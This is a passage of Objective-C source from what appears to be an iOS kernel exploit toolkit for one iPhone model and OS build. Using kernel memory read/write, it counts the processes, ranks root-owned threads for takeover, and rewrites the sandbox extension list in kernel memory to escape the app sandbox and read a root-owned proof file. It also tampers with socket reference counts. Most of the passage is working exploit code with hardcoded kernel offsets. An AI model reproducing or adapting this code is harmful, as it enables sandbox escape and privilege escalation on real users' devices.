            if (procOut) *procOut = w[0];
            if (taskOut) *taskOut = task;
            if (ucredUidOut) *ucredUidOut = uid;
            (void)taskSlideOut;
            return YES;
        }
    }
    return NO;
}

static BOOL RA4CalibrateSharedSlideOffset(uint64_t selfTask, uint32_t *localSlideOut, uint32_t *slideOffOut) {
    intptr_t ls = 0;
    uint32_t cnt = _dyld_image_count();
    for (uint32_t i = 0; i < cnt; ++i) {
        const char *nm = _dyld_get_image_name(i);
        if (nm && (strstr(nm, "libsystem_c.dylib") || strstr(nm, "libSystem.B.dylib"))) {
            ls = _dyld_get_image_vmaddr_slide(i);
            break;
        }
    }
    uint32_t ls32 = (uint32_t)ls;
    const uint32_t cands[] = {0x644, 0x648, 0x640, 0x64c};
    for (unsigned i = 0; i < sizeof(cands)/sizeof(cands[0]); ++i) {
        uint32_t v = RA4Read32Val(selfTask + cands[i]);
        if (v == ls32 && v != 0) {
            if (localSlideOut) *localSlideOut = ls32;
            if (slideOffOut) *slideOffOut = cands[i];
            return YES;
        }
    }
    // If shared cache slide is 0 (unlikely on iOS), still accept v==ls32 with non-0 header diff check skipped.
    return NO;
}


// ---- V4L: PID-hash bulk census + active uid=0 thread ranking ----
typedef struct {
    uint64_t proc, task, thr, tro;
    uint32_t pid, ctid;
    int sbMinus1;
    int activeHits;
    int procActiveHits;
    char comm[17];
} RA4RootCand;

static uint64_t RA4U64At(const uint8_t *p, size_t off) {
    uint64_t v = 0; memcpy(&v, p + off, sizeof(v)); return v;
}
static uint32_t RA4U32At(const uint8_t *p, size_t off) {
    uint32_t v = 0; memcpy(&v, p + off, sizeof(v)); return v;
}

// Enumerate all procs via pidHash buckets (fast, O(hash + procs)), fallback to PID hash lookup scan.
static int RA4CollectAllProcs(uint64_t *outProcs, int maxOut) {
    int count = 0;
    if (!outProcs || maxOut <= 0) return 0;
    uint64_t slide = (uint64_t)[sHostCtx slide];
    uint64_t desc = 0;
    if (!RA4ReadQ(0xfffffff00ad941f8ULL + slide, &desc)) return 0;
    unsigned shift = (unsigned)((desc >> 48) & 0xff);
    if (shift < 32 || shift > 63) {
        RHFileLog([NSString stringWithFormat:@"[RA4] pidHash bad shift=%u desc=0x%llx, using pid scan fallback", shift, desc]);
        for (uint32_t pid = 1; pid <= 4096 && count < maxOut; ++pid) {
            uint64_t w[12] = {0};
            [gKrwLock lock];
            BOOL ok = [sHostCtx hostFindProcByPID:pid outWords:w error:nil];
            [gKrwLock unlock];
            if (ok && RA4IsKptr(w[0])) outProcs[count++] = w[0];
        }
        return count;
    }
    uint64_t mask = UINT64_MAX >> shift;
    uint64_t hashTable = desc | UINT64_C(0x00ff000000000000);
    uint64_t nBuckets = mask + 1;
    if (nBuckets == 0 || nBuckets > 1048576ULL) return 0;
    uint64_t totalBytes = nBuckets * 8ULL;
    if (!RA4ValidKernelSpan(hashTable, totalBytes)) {
        RHFileLog([NSString stringWithFormat:@"[RA4] pidHash table span invalid 0x%llx size=%llu", hashTable, totalBytes]);
        return 0;
    }
    uint8_t *buf = (uint8_t *)malloc((size_t)totalBytes);
    if (!buf) return 0;
    BOOL readOk = YES;
    for (uint64_t off = 0; off < totalBytes; off += 0x400) {
        size_t c = (size_t)((totalBytes - off) > 0x400 ? 0x400 : (totalBytes - off));
        if (!RA4ReadRaw(hashTable + off, buf + off, c)) { readOk = NO; break; }
    }
    if (!readOk) { free(buf); return 0; }
    for (uint64_t b = 0; b < nBuckets && count < maxOut; ++b) {
        uint64_t rawLink = RA4U64At(buf, (size_t)(b * 8));
        for (unsigned depth = 0; depth < 32 && rawLink && count < maxOut; ++depth) {
            uint64_t link = RA4Canon(rawLink);
            if (!RA4IsKptr(link) || link < 0xa0 || !RA4ValidKernelSpan(link - 0x40, 8)) break;
            uint64_t pidW = 0;
            if (!RA4ReadQ(link - 0x40, &pidW)) break;
            uint32_t pid = (uint32_t)pidW;
            uint64_t proc = link - 0xa0;
            BOOL dup = NO;
            for (int i = 0; i < count; ++i) if (outProcs[i] == proc) { dup = YES; break; }
            if (!dup && pid < 100000) { outProcs[count++] = proc; }
            uint64_t nxt = 0;
            if (!RA4ReadQ(link, &nxt)) break;
            rawLink = nxt;
        }
    }
    free(buf);
    RHFileLog([NSString stringWithFormat:@"[RA4] pidHash census collected %d procs (buckets=%llu)", count, nBuckets]);
    return count;
}

static BOOL RA4ReadThrActive(uint64_t thr, int *activeOut) {
    uint64_t cd = RA4ReadPtr(thr + RA4_THREAD_CPU_DATA);
    if (!RA4IsKptr(cd)) { *activeOut = 0; return NO; }
    uint64_t act = RA4ReadPtr(cd + RA4_CPU_ACTIVE_THREAD);
    *activeOut = (act == thr) ? 1 : 0;
    return YES;
}

static int RA4ScoreCand(const RA4RootCand *a) {
    int sa = a->activeHits * 10000 + a->procActiveHits * 50 + a->sbMinus1 * 500;
    if (strcmp(a->comm, "dtappserviced") == 0) sa += 5000000;
    return sa;
}
static int RA4CmpCand(const void *pa, const void *pb) {
    const RA4RootCand *a = (const RA4RootCand *)pa;
    const RA4RootCand *b = (const RA4RootCand *)pb;
    int sa = RA4ScoreCand(a);
    int sb = RA4ScoreCand(b);
    if (sa != sb) return (sb > sa) ? 1 : -1;
    if (a->sbMinus1 != b->sbMinus1) return b->sbMinus1 - a->sbMinus1;
    if (a->pid != b->pid) return (a->pid < b->pid) ? -1 : 1;
    if (a->ctid != b->ctid) return (a->ctid < b->ctid) ? -1 : 1;
    return 0;
}


// ---- V4N: reversible A-05 local sandbox ext_set extension for local stat/read proof ----
static BOOL RA4ExtNodeCStr(uint64_t clsPtr, char *out, size_t cap) {
    if (!RA4IsKptr(clsPtr) || !out || cap == 0) return NO;
    size_t room = (size_t)(0x4000 - (clsPtr & 0x3fff));
    size_t n = room < 64 ? room : 64;
    if (n == 0) return NO;
    if (n > cap - 1) n = cap - 1;
    if (!RA4ReadRaw(clsPtr, out, n)) return NO;
    out[n] = '\0';
    char *nul = strchr(out, '\0');
    if (nul) *nul = '\0';
    return YES;
}

// Runs while carrier is open and fuse active. Never touches target process; only self sandbox ext_set heap nodes.
static NSDictionary *RA4VerifyRootFileLocal(NSString *expectedTokenSubstr) {
    NSMutableDictionary *o = [NSMutableDictionary dictionary];
    const char *path = "/private/var/root/ra_uid0_proof.txt";
    o[@"path"] = @(path);

    // Try unassisted read first (in case sandbox already allows).
    struct stat st0;
    memset(&st0, 0, sizeof(st0));
    if (stat(path, &st0) == 0 && st0.st_uid == 0) {
        char buf[512]; memset(buf, 0, sizeof(buf));
        int fd = open(path, O_RDONLY);
        ssize_t nr = fd >= 0 ? read(fd, buf, sizeof(buf)-1) : -1;
        if (fd >= 0) close(fd);
        NSString *txt = nr > 0 ? [NSString stringWithUTF8String:buf] : nil;
        BOOL tokOk = txt && (!expectedTokenSubstr.length || [txt containsString:expectedTokenSubstr]);
        o[@"unassisted_ok"] = @(tokOk);
        o[@"st_uid"] = @(st0.st_uid);
        o[@"st_gid"] = @(st0.st_gid);
        o[@"st_mode"] = @((unsigned long)st0.st_mode);
        o[@"content"] = txt ?: @"";
        o[@"local_proof_ok"] = @(tokOk);
        return o;
    }

    // Reversible ext_set sandbox-container class rewrite (exact A-05 / sbx_tool.py recipe on A15 24A437).
    uint64_t w[12] = {0};
    [gKrwLock lock];
    BOOL fok = [sHostCtx hostFindProcByPID:(uint32_t)getpid() outWords:w error:nil];
    [gKrwLock unlock];
    if (!fok || !w[0] || !w[1]) { o[@"error"] = @"self proc lookup failed"; return o; }
    uint64_t procRo = RA4ReadPtr(w[0] + 0x18);
    uint64_t ucred = RA4ReadPtr(procRo + 0x30);
    uint64_t label = RA4IsKptr(ucred) ? RA4ReadPtr(ucred + 0x78) : 0;
    uint64_t sandbox = RA4IsKptr(label) ? RA4ReadPtr(label + 0x10) : 0;
    uint64_t ext_set = RA4IsKptr(sandbox) ? RA4ReadPtr(sandbox + 0x10) : 0;
    o[@"ext_set"] = [NSString stringWithFormat:@"0x%llx", ext_set];
    if (!RA4ValidKernelSpan(ext_set, 0x48)) { o[@"error"] = @"ext_set span invalid"; return o; }

    uint64_t b_orig = 0, hdr = 0, hdr_next_raw = 0, hdr_cls_raw = 0;
    BOOL found = NO;
    for (unsigned b = 0; b < 9 && !found; ++b) {
        uint64_t slotRaw = 0;
        if (!RA4ReadQ(ext_set + 8*b, &slotRaw)) continue;
        uint64_t cur = RA4Canon(slotRaw);
        for (int step = 0; step < 16 && RA4ValidKernelSpan(cur, 0x18); ++step) {
            uint64_t nxtRaw = 0, clsRaw = 0;
            if (!RA4ReadQ(cur, &nxtRaw) || !RA4ReadQ(cur + 0x10, &clsRaw)) break;
            char clsName[72]; memset(clsName, 0, sizeof(clsName));
            RA4ExtNodeCStr(RA4Canon(clsRaw), clsName, sizeof(clsName));
            if (strcmp(clsName, "com.apple.sandbox.container") == 0) {
                b_orig = b; hdr = cur; hdr_next_raw = nxtRaw; hdr_cls_raw = clsRaw; found = YES; break;
            }
            uint64_t nc = RA4Canon(nxtRaw);
            if (nc == cur) break;
            cur = nc;
        }
    }
    if (!found) { o[@"error"] = @"sandbox.container node not found"; return o; }

    uint64_t ext_addr = 0, orig_dlen = 0, data_ptr = 0;
    uint64_t ehRaw = 0;
    if (!RA4ReadQ(hdr + 8, &ehRaw)) { o[@"error"] = @"ext head read fail"; return o; }
    uint64_t cur = RA4Canon(ehRaw);
    for (int i = 0; i < 16 && RA4ValidKernelSpan(cur, 0x50); ++i) {
        if ((cur & 0x3fff) + 0x50 > 0x4000) break;
        uint8_t buf[0x50];
        if (!RA4ReadRaw(cur, buf, sizeof(buf))) break;
        uint8_t typ = buf[0x36];
        uint64_t dlen = RA4U64At(buf, 0x48);
        uint64_t dptr = RA4Canon(RA4U64At(buf, 0x40));
        if (typ == 0 && dlen >= 80 && dlen <= 0x10000 && RA4ValidKernelSpan(dptr, 8) &&
            ((dptr & 0x3fff) + ((dlen < 104 ? dlen : 104)) <= 0x4000)) {
            ext_addr = cur; orig_dlen = dlen; data_ptr = dptr; break;
        }
        uint64_t nxtRaw = RA4U64At(buf, 0);
        uint64_t nc = RA4Canon(nxtRaw);
        if (nc == cur) break;
        cur = nc;
    }
    if (!ext_addr) { o[@"error"] = @"suitable ext node not found"; return o; }

    size_t save_len = orig_dlen < 104 ? (size_t)orig_dlen : 104;
    uint8_t savedData[104];
    memset(savedData, 0, sizeof(savedData));
    uint64_t b0_raw = 0, slot_raw = 0, cur_next_raw = 0;
    if (!RA4ReadRaw(data_ptr, savedData, save_len) ||
        !RA4ReadQ(ext_set, &b0_raw) ||
        !RA4ReadQ(ext_set + 8*b_orig, &slot_raw) ||
        !RA4ReadQ(hdr, &cur_next_raw)) {
        o[@"error"] = @"backup read failed"; return o;
    }

    const uint8_t newCls[40] = "com.apple.app-sandbox.read-write";
    BOOL applied = NO;
    NSMutableDictionary *proof = [NSMutableDictionary dictionary];
    @try {
        BOOL wOk = RA4WriteRaw(data_ptr + 32, newCls, 40);
        uint8_t rbCls[40]; memset(rbCls, 0, sizeof(rbCls));
        wOk = wOk && RA4ReadRaw(data_ptr + 32, rbCls, 40) && memcmp(rbCls, newCls, 40) == 0;
        wOk = wOk && RA4WriteQ(hdr + 0x10, data_ptr + 32);
        const uint8_t slash8[8] = {'/', 0, 0, 0, 0, 0, 0, 0};
        wOk = wOk && RA4WriteRaw(data_ptr, slash8, 8);
        wOk = wOk && RA4WriteQ(ext_addr + 0x48, 1);
        wOk = wOk && RA4WriteQ(ext_set + 8*b_orig, cur_next_raw);
        wOk = wOk && RA4WriteQ(hdr, b0_raw);
        wOk = wOk && RA4WriteQ(ext_set, hdr);
        applied = YES;
        proof[@"sbx_apply_writes_ok"] = @(wOk);
        if (!wOk) return o;

        struct stat st;
        memset(&st, 0, sizeof(st));
        int src = stat(path, &st);
        proof[@"stat_rc"] = @(src);
        if (src == 0) {
            proof[@"st_uid"] = @(st.st_uid);
            proof[@"st_gid"] = @(st.st_gid);
            proof[@"st_mode"] = @((unsigned long)st.st_mode);
            proof[@"st_size"] = @((long long)st.st_size);
            char cbuf[512]; memset(cbuf, 0, sizeof(cbuf));
            int fd = open(path, O_RDONLY);
            ssize_t nr = fd >= 0 ? read(fd, cbuf, sizeof(cbuf)-1) : -1;
            if (fd >= 0) close(fd);
            proof[@"read_bytes"] = @(nr);
            NSString *txt = nr > 0 ? [NSString stringWithUTF8String:cbuf] : nil;
            proof[@"content"] = txt ?: @"";
            BOOL uidOk = (st.st_uid == 0);
            BOOL tokOk = txt && (!expectedTokenSubstr.length || [txt containsString:expectedTokenSubstr]);
            proof[@"st_uid_is_0"] = @(uidOk);
            proof[@"token_match"] = @(tokOk);
            proof[@"local_proof_ok"] = @(uidOk && tokOk);
        }
    } @finally {
        // Exact reverse restore from sbx_tool.py (links first, then cls ptr, data and dlen).
        BOOL rOk = YES;
        rOk = RA4WriteQ(ext_set + 8*b_orig, slot_raw) && rOk;
        rOk = RA4WriteQ(ext_set, b0_raw) && rOk;
        rOk = RA4WriteQ(hdr, hdr_next_raw) && rOk;
        rOk = RA4WriteQ(hdr + 0x10, hdr_cls_raw) && rOk;
        rOk = RA4WriteRaw(data_ptr, savedData, save_len) && rOk;
        rOk = RA4WriteQ(ext_addr + 0x48, orig_dlen) && rOk;
        uint64_t clsRb = 0, dlenRb = 0;
        uint8_t dataRb[104]; memset(dataRb, 0, sizeof(dataRb));
        RA4ReadQ(hdr + 0x10, &clsRb);
        RA4ReadQ(ext_addr + 0x48, &dlenRb);
        BOOL dataRbOk = RA4ReadRaw(data_ptr, dataRb, save_len);
        BOOL rbMatch = (clsRb == hdr_cls_raw) && (dlenRb == orig_dlen) && dataRbOk && (memcmp(dataRb, savedData, save_len) == 0);
        proof[@"sbx_restore_ok"] = @(rOk && rbMatch);
        o[@"verify_detail"] = proof;
        o[@"local_proof_ok"] = @(rOk && rbMatch && [proof[@"local_proof_ok"] boolValue]);
    }
    return o;
}

static int l_u4_ra4_verify_root_token(lua_State *L) {
    const char *sub = lua_tostring(L, 1);
    NSString *tokenSub = sub ? [NSString stringWithUTF8String:sub] : @"";
    NSMutableDictionary *res = [NSMutableDictionary dictionary];
    res[@"marker"] = @"RA4_UID0_V4N";
    uint64_t t0 = RHNowNs();
    uint64_t so = 0; uint32_t origUC = 0, origRetain = 0;
    BOOL fuseActive = NO;
    NSString *err = nil;
    @try {
        if (gRA4OpenedOnce) { err = @"latch already used in this process"; }
        else if (!RA4OpenCarrierOnceInProcess(&err)) { if (!err) err = @"open carrier failed"; }
        else {
            Ivar ivSo = class_getInstanceVariable([KRWContext class], "_socketCarrierSocket");
            if (ivSo) so = *(uint64_t *)((char *)(__bridge void *)sHostCtx + ivar_getOffset(ivSo));
            if (!RA4IsKptr(so) || !RA4Read32(so + RA4_SO_USECOUNT, &origUC) ||
                !RA4Read32(so + RA4_SO_RETAIN, &origRetain) || origUC < 1 || origRetain != 0 ||
                !RA4WriteFusePair(so, origUC + 0x100, 1)) {
                err = @"fuse apply failed";
            } else {
                fuseActive = YES;
                res[@"fuse_ok"] = @YES;
                NSDictionary *v = RA4VerifyRootFileLocal(tokenSub);
                res[@"verify"] = v;
                res[@"local_proof_ok"] = @( [v[@"local_proof_ok"] boolValue] );
            }
        }
    } @catch (NSException *ex) { err = ex.reason ?: @"exception"; }
    @finally {
        if (fuseActive && so) res[@"fuse_disarmed"] = @(RA4WriteFusePair(so, origUC, origRetain));
        BOOL cok = YES, act = NO;
        if (sHostCtx) {
            @try { cok = [sHostCtx closeA15HostSessionWithError:nil]; act = [sHostCtx isStableSocketCarrierActive]; }
            @catch (...) { cok = NO; }
        }
        res[@"close_clean_verified"] = @(cok && !act);
        res[@"elapsed_ms"] = @((RHNowNs() - t0)/1000000ULL);
        if (err) res[@"error"] = err;
    }
    NSData *j = [NSJSONSerialization dataWithJSONObject:res options:0 error:nil];
    lua_pushlstring(L, (const char *)j.bytes, j.length);
    return 1;
}

static int l_u4_ra4_status(lua_State *L) {
    RHEnsureInit();
    char b[64] = {0}; size_t bs = sizeof(b);
    sysctlbyname("kern.osversion", b, &bs, NULL, 0);
    NSDictionary *d = @{
        @"marker": @"RA4_UID0_V4N",
        @"build": [NSString stringWithUTF8String:b],
        @"unsafe_krw": @(atomic_load(&gUnsafeKrwAllowed)),
        @"latch_used": @(gRA4OpenedOnce ? 1 : 0),
        @"carrier_active": @((sHostCtx && [sHostCtx isStableSocketCarrierActive]) ? 1 : 0),
    };
    NSData *j = [NSJSONSerialization dataWithJSONObject:d options:0 error:nil];
    lua_pushlstring(L, (const char *)j.bytes, j.length);
    return 1;
}

static int l_u4_ra4_run(lua_State *L) {
    RHEnsureInit();
    uint32_t hintPid = (lua_gettop(L) >= 1) ? (uint32_t)lua_arg_u64(L, 1) : 0;
    uint32_t threadIndex = (lua_gettop(L) >= 2) ? (uint32_t)lua_arg_u64(L, 2) : 2;
    BOOL onlyStageA = (lua_gettop(L) >= 3) ? (lua_arg_u64(L, 3) != 0) : NO;
    if (threadIndex == 0) threadIndex = 2; // ADAM verified dtdeviceinfod clean index 2
    NSMutableDictionary *res = [NSMutableDictionary dictionary];
    res[@"marker"] = @"RA4_UID0_V4N"; RHFileLog(@"[RA4] === u4_ra4_run START (V4N) ===");
    uint64_t t0 = RHNowNs();
    char mname[64] = {0}, bstr[64] = {0};
    size_t ms = sizeof(mname), bs = sizeof(bstr);
    sysctlbyname("hw.machine", mname, &ms, NULL, 0);
    sysctlbyname("kern.osversion", bstr, &bs, NULL, 0);
    res[@"build"] = [NSString stringWithUTF8String:bstr];
    NSString *openLog = nil, *err = nil;
    uint64_t so = 0;
    uint32_t origUC = 0, origRetain = 0;
    BOOL fuseActive = NO;

    @try {
        if (strcmp(mname, "iPhone14,7") != 0 || strcmp(bstr, "24A437") != 0) {
            err = @"hard gate failed (iPhone14,7/24A437 required)";
        } else if (atomic_load(&gUnsafeKrwAllowed)) {
            err = @"unsafe_krw != 0, refuse";
        } else if (!RA4OpenCarrierOnceInProcess(&openLog)) {
            err = openLog ?: @"open carrier failed";
        } else {
            // Apply soclose hard fuse IMMEDIATELY before any other work.
            Ivar ivSo = class_getInstanceVariable([KRWContext class], "_socketCarrierSocket");
            if (ivSo) so = *(uint64_t *)((char *)(__bridge void *)sHostCtx + ivar_getOffset(ivSo));
            res[@"carrier_socket"] = [NSString stringWithFormat:@"0x%llx", so];
            if (!RA4IsKptr(so) || !RA4Read32(so + RA4_SO_USECOUNT, &origUC) ||
                !RA4Read32(so + RA4_SO_RETAIN, &origRetain) || origUC < 1) {
                err = @"cannot read carrier socket usecount/retain for fuse";
            } else if (origRetain != 0) {
                err = @"carrier socket retain already nonzero before fuse";
            } else if (!RA4WriteFusePair(so, origUC + 0x100, 1)) {
                err = @"soclose fuse write/readback failed";
            } else {
                fuseActive = YES;
                RHFileLog([NSString stringWithFormat:@"[RA4] carrier open + fuse OK so=0x%llx uc=%u retain=1", so, origUC]);
                res[@"fuse_ok"] = @YES;
                res[@"fuse_usecount"] = @(RA4Read32Val(so + RA4_SO_USECOUNT));
                res[@"fuse_retain"] = @(RA4Read32Val(so + RA4_SO_RETAIN));

                uint64_t w[12] = {0};
                [gKrwLock lock];
                BOOL fok = [sHostCtx hostFindProcByPID:(uint32_t)getpid() outWords:w error:nil];
                [gKrwLock unlock];
                uint64_t selfTask = w[2];
                if (!fok || !RA4IsKptr(selfTask)) {
                    err = @"self task lookup failed";
                } else {
                    RA4RegRO(w[1]); // proc_ro RO
                    if (w[8]) RA4RegRO(RA4ReadPtr(w[0] + 0x18)); // ucred page RO
                    uint32_t localSlide = 0, slideOff = 0;
                    if (!RA4CalibrateSharedSlideOffset(selfTask, &localSlide, &slideOff)) {
                        err = @"shared cache slide offset calibration failed";
                    } else {
                        res[@"shared_slide"] = @(localSlide);
                        res[@"slide_off"] = [NSString stringWithFormat:@"0x%x", slideOff];

                        // Stage A: self-test on our own spin thread (full TRO dance + getpid + restore).
                        atomic_store(&gRA4SpinStop, 0);
                        atomic_store(&gRA4SpinDone, 0);
                        pthread_t spinPt = NULL;
                        int spRc = pthread_create(&spinPt, NULL, RA4SpinMain, NULL);
                        uint64_t spinThread = 0, spinTro = 0;
                        BOOL spRes = NO;
                        if (spRc == 0 && spinPt) {
                            mach_port_t spMach = pthread_mach_thread_np(spinPt);
                            usleep(50000);
                            spRes = RA4ResolveThreadFromMachPort(selfTask, spMach, &spinThread, &spinTro);
                            if (spMach) mach_port_deallocate(mach_task_self(), spMach);
                        }
                        if (!spRes) {
                            err = @"Stage A spin thread resolve failed";
                        } else {
                            NSMutableDictionary *sa = [NSMutableDictionary dictionary];
                            RHFileLog(@"[RA4] Stage A start (own spin thread)"); res[@"stageA"] = sa;
                            BOOL saOk = RA4RunOneSession(sa, nil, @"stageA", 0,
                                selfTask, spinThread, spinThread, selfTask, spinTro,
                                (uint32_t)getpid(), localSlide, localSlide, nil);
                            // Stop own spin thread cleanly.
                            atomic_store(&gRA4SpinStop, 1);
                            for (unsigned t = 0; t < 200; ++t) {
                                if (atomic_load(&gRA4SpinDone)) break;
                                usleep(10000);
                            }
                            if (atomic_load(&gRA4SpinDone)) pthread_join(spinPt, NULL);
                            RHFileLog([NSString stringWithFormat:@"[RA4] Stage A done ok=%d", saOk]); res[@"stageA_ok"] = @(saOk);

                            // Stage B runs ONLY if Stage A passed 100% AND Stage A helper/wake threads fully joined.
                            BOOL cleanOwn = ([sa[@"helper_joined"] boolValue] && [sa[@"wake_joined"] boolValue]);
                            res[@"stageA_clean_for_stageB"] = @(saOk && cleanOwn);
                            if (onlyStageA) { res[@"stageB_skipped"] = @"onlyStageA requested"; }
                            else if (saOk && cleanOwn) {
                                RHFileLog(@"[RA4] Stage B start (V4N active uid=0 census)");
                                res[@"root_census"] = [NSMutableArray array];
                                NSMutableArray *rootCensus = res[@"root_census"];

                                // Collect all procs once, filter uid==0, pid>1, pid!=self.
                                uint64_t allProcs[2048];
                                int nAll = RA4CollectAllProcs(allProcs, 2048);
                                res[@"all_proc_count"] = @(nAll);
                                int selfPid = (int)getpid();

                                // Build candidate thread pool (dedup by thread addr), uid==0 only.
                                RA4RootCand pool[1024];
                                int nPool = 0;

                                for (int pi = 0; pi < nAll; ++pi) {
                                    uint64_t proc = allProcs[pi];
                                    uint32_t pid = RA4Read32Val(proc + RA4_PROC_PID);
                                    if (pid <= 1 || pid == (uint32_t)selfPid) continue;
                                    uint64_t procRo = RA4ReadPtr(proc + 0x18);
                                    if (!RA4IsKptr(procRo)) continue;
                                    uint64_t ucred = RA4ReadPtr(procRo + RA4_PROC_RO_UCRED);
                                    if (!RA4IsKptr(ucred)) continue;
                                    RA4RegRO(ucred);
                                    uint32_t uid = RA4Read32Val(ucred + RA4_UCRED_UID);
                                    if (uid != 0) continue;
                                    uint64_t label = RA4ReadPtr(ucred + 0x78);
                                    uint64_t sbSlot = 0;
                                    if (RA4IsKptr(label)) RA4ReadQ(label + 0x10, &sbSlot);
                                    int sbM1 = (sbSlot == UINT64_MAX) ? 1 : 0;
                                    uint64_t task = RA4ReadPtr(procRo + 0x8);
                                    if (!RA4IsKptr(task)) continue;
                                    char comm[17] = {0};
                                    RA4ReadRaw(proc + RA4_PROC_PCOMM, comm, 16);
                                    if (strcmp(comm, "launchd") == 0) continue;

                                    uint64_t headLink = task + RA4_TASK_THREADS;
                                    uint64_t cur = RA4ReadPtr(headLink);
                                    int pThreads = 0, pCandAdded = 0;
                                    NSMutableArray *thrAddrs = [NSMutableArray array];
                                    for (int li = 0; li < 32 && RA4IsKptr(cur) && cur != headLink; ++li) {
                                        pThreads++;
                                        [thrAddrs addObject:[NSValue valueWithBytes:&cur objCType:@encode(uint64_t)]];
                                        uint64_t tro = RA4ReadPtr(cur + RA4_THREAD_T_TRO);
                                        uint64_t optsQ = 0; RA4ReadQ(cur + RA4_THREAD_OPTIONS, &optsQ);
                                        uint32_t ctid = RA4Read32Val(cur + RA4_THREAD_CTID);
                                        uint32_t astV = RA4Read32Val(cur + RA4_THREAD_AST);
                                        BOOL already = NO;
                                        for (int k = 0; k < nPool; ++k) if (pool[k].thr == cur) { already = YES; break; }
                                        if (!already && nPool < 1024 && tro && RA4ReadPtr(tro + RA4_TRO_OWNER) == cur &&
                                            RA4ReadPtr(tro + RA4_TRO_TASK) == task &&
                                            (optsQ & RA4_TH_IN_MACH_EXC) == 0 && ctid != 0 && !(astV & RA4_AST_GUARD)) {
                                            memset(&pool[nPool], 0, sizeof(RA4RootCand));
                                            pool[nPool].proc = proc; pool[nPool].task = task;
                                            pool[nPool].thr = cur; pool[nPool].tro = tro;
                                            pool[nPool].pid = pid; pool[nPool].ctid = ctid;
                                            pool[nPool].sbMinus1 = sbM1;
                                            strncpy(pool[nPool].comm, comm, 16);
                                            pool[nPool].activeHits = 0; pool[nPool].procActiveHits = 0;
                                            nPool++; pCandAdded++;
                                        }
                                        uint64_t nxt = RA4ReadPtr(cur + RA4_THREAD_CHAIN_NEXT);
                                        if (!RA4IsKptr(nxt) || nxt == cur || nxt == headLink) break;
                                        cur = nxt;
                                    }
                                    // Sample each thread in this root proc for active_thread right now (3 rounds interleaved below)
                                    NSMutableDictionary *entry = [NSMutableDictionary dictionaryWithDictionary:@{
                                        @"pid": @(pid), @"comm": [NSString stringWithUTF8String:comm],
                                        @"uid": @(uid), @"sandbox_slot": [NSString stringWithFormat:@"0x%llx", sbSlot],
                                        @"sb_minus1": @(sbM1), @"n_threads": @(pThreads), @"cand_added": @(pCandAdded),
                                        @"task": [NSString stringWithFormat:@"0x%llx", task]
                                    }];
                                    [rootCensus addObject:entry];
                                    // Stash temporary thread list pointer in pool via matching proc later for sampling.
                                }

                                // Interleaved sampling: 4 rounds x 120ms across all candidates (keeps time window compact).
                                for (int rd = 0; rd < 4; ++rd) {
                                    for (int k = 0; k < nPool; ++k) {
                                        uint64_t curTro = RA4ReadPtr(pool[k].thr + RA4_THREAD_T_TRO);
                                        if (curTro != pool[k].tro) continue;
                                        int act = 0;
                                        if (RA4ReadThrActive(pool[k].thr, &act) && act) pool[k].activeHits++;
                                    }
                                    if (rd < 3) usleep(120000);
                                }
                                // Compute procActiveHits directly from pool activeHits grouped by pid (sum of thread activeHits).
                                for (int k = 0; k < nPool; ++k) {
                                    int sum = 0;
                                    for (int j = 0; j < nPool; ++j) if (pool[j].pid == pool[k].pid) sum += pool[j].activeHits;
                                    pool[k].procActiveHits = sum;
                                }
                                qsort(pool, (size_t)nPool, sizeof(RA4RootCand), RA4CmpCand);

                                NSMutableArray *poolDesc = [NSMutableArray array];
                                int dumpN = nPool < 24 ? nPool : 24;
                                for (int k = 0; k < dumpN; ++k) {
                                    [poolDesc addObject:[NSString stringWithFormat:@"%s(pid=%u) ctid=%u sbM1=%d actHits=%d pAct=%d thr=0x%llx",
                                        pool[k].comm, pool[k].pid, pool[k].ctid, pool[k].sbMinus1, pool[k].activeHits, pool[k].procActiveHits, pool[k].thr]];
                                }
                                res[@"top_root_candidates"] = poolDesc;
                                res[@"root_cand_pool_size"] = @(nPool);
                                RHFileLog([NSString stringWithFormat:@"[RA4] root census done pool=%d top=%@", nPool, poolDesc.count ? poolDesc[0] : @"none"]);

                                if (nPool == 0) {
                                    res[@"stageB_error"] = @"no eligible uid=0 candidate threads found in census";
                                } else {
                                    uint64_t triedThr[16] = {0};
                                    int triedN = 0;
                                    NSMutableArray *attempts = [NSMutableArray array];
                                    res[@"stageB_attempts"] = attempts;
                                    BOOL anyOk = NO;
                                    NSMutableDictionary *bestSb = nil;
                                    NSString *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
                                    NSString *proofPath = [docs stringByAppendingPathComponent:@"ra_uid0_proof.txt"];
                                    res[@"proof_path"] = proofPath;
                                    uint32_t bestRuid = UINT32_MAX, bestReuid = UINT32_MAX;

                                    // Track dtappserviced pid for fresh worker thread re-enumeration
                                    uint32_t dtAppPid = 0;
                                    uint64_t dtAppProc = 0, dtAppTask = 0;
                                    for (int k = 0; k < nPool; ++k) {
                                        if (strcmp(pool[k].comm, "dtappserviced") == 0) {
                                            dtAppPid = pool[k].pid; dtAppProc = pool[k].proc; dtAppTask = pool[k].task; break;
                                        }
                                    }
                                    for (int ai = 0; ai < 16; ++ai) {
                                        // Periodic refresh: append newly spawned dtappserviced threads into pool
                                        if (dtAppTask && RA4IsKptr(dtAppTask)) {
                                            uint64_t hl = dtAppTask + RA4_TASK_THREADS;
                                            uint64_t cur = RA4ReadPtr(hl);
                                            for (int li = 0; li < 32 && RA4IsKptr(cur) && cur != hl && nPool < 1020; ++li) {
                                                BOOL already = NO;
                                                for (int q = 0; q < nPool; ++q) if (pool[q].thr == cur) { already = YES; break; }
                                                uint64_t tro = RA4ReadPtr(cur + RA4_THREAD_T_TRO);
                                                uint64_t optsQ = 0; RA4ReadQ(cur + RA4_THREAD_OPTIONS, &optsQ);
                                                uint32_t ctid = RA4Read32Val(cur + RA4_THREAD_CTID);
                                                uint32_t astV = RA4Read32Val(cur + RA4_THREAD_AST);
                                                if (!already && tro && RA4ReadPtr(tro + RA4_TRO_OWNER) == cur &&
                                                    RA4ReadPtr(tro + RA4_TRO_TASK) == dtAppTask &&
                                                    (optsQ & RA4_TH_IN_MACH_EXC) == 0 && ctid != 0 && !(astV & RA4_AST_GUARD)) {
                                                    memset(&pool[nPool], 0, sizeof(RA4RootCand));
                                                    pool[nPool].proc = dtAppProc; pool[nPool].task = dtAppTask;
                                                    pool[nPool].thr = cur; pool[nPool].tro = tro;
                                                    pool[nPool].pid = dtAppPid; pool[nPool].ctid = ctid;
                                                    pool[nPool].sbMinus1 = 1;
                                                    strcpy(pool[nPool].comm, "dtappserviced");
                                                    pool[nPool].activeHits = 1; pool[nPool].procActiveHits = 2;
